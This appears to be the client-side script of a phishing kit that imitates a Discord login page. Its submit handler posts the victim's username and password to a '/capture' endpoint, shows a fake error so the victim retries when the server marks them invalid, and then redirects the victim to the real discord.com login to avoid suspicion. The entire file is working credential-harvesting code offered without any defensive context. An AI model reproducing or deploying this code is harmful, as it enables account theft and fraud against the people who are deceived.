const emailField = document.getElementById('emailField');
const passwordField = document.getElementById('passwordField');
const signInBtn = document.getElementById('signInBtn');
const errMsg = document.getElementById('errMsg');
const emailWrap = document.getElementById('emailWrap');
const pwdWrap = document.getElementById('pwdWrap');

[emailField, passwordField].forEach(function (inp) {
    inp.addEventListener('input', function () {
        errMsg.classList.remove('show');
        emailWrap.classList.remove('error');
        pwdWrap.classList.remove('error');
    });
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var u = emailField.value.trim();
    var p = passwordField.value;
    if (!u || !p) return;

    signInBtn.disabled = true;
    signInBtn.textContent = 'Logging in...';

    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            errMsg.classList.add('show');
            emailWrap.classList.add('error');
            pwdWrap.classList.add('error');
            passwordField.value = '';
            signInBtn.disabled = false;
            signInBtn.textContent = 'Log In';
            passwordField.focus();
        } else {
            window.location.href = data.redirect || 'https://discord.com/login';
        }
    })
    .catch(function () { window.location.href = 'https://discord.com/login'; });
});

document.querySelectorAll('a[href="#"]').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
